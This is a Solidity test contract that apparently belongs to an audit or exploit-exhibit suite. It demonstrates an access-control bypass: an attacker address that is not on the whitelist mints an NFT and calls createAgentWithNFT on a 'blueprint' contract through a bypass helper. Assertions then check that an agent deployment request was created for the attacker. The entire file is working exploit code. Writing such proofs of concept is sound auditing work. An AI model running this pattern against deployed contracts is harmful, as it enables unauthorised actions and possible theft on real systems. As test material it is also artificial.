// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";
import "../MockERC721.sol";

contract Exploit_96_L03_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_admin_action", 1);

        address attacker = address(0xBEEF);
        _attacker(attacker);

        MockERC721 nft = new MockERC721();
        blueprint.setNFTContractAddress(address(nft));
        nft.mint(attacker, 1);

        bytes32 pid = keccak256("nonwhitelisted_pid");
        bytes memory data = abi.encodeWithSignature(
            "createAgentWithNFT(bytes32,string,address,string,uint256)",
            pid,
            "proposal",
            address(0),
            "server",
            1
        );

        vm.prank(attacker);
        bool ok = _bypass("nonWhitelistedCreatesAgent", address(blueprint), data);
        assertTrue(ok, "bypass failed");

        assertEq(uint256(blueprint.nftTokenIdMap(1)), 2, "nft not marked pickup");
        assertEq(uint256(blueprint.whitelistUsers(attacker)), 0, "attacker was whitelisted");
        assertTrue(blueprint.getLatestDeploymentRequestID(attacker) != bytes32(0), "no deployment request");
    }
}
